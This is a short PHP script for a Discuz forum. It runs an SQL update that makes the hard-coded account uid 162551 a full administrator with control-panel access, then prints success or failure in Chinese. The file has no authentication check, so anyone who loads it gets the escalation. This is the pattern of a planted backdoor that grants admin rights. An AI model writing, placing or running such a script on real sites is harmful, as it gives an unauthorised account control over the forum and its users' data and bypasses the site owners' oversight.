<?php
	require_once '../class/class_core.php' ;
	$discuz = & DISCUZ_CORE::instance();
	$discuz->init();
	
	$sql = "UPDATE ".DB::table('common_member')." 
			SET `adminid`='1',`allowadmincp`='1',`groupid`=1 
			WHERE `uid`='162551'; ";
			
	$r = DB::query($sql);
	echo $r?'成功':'失败';
?>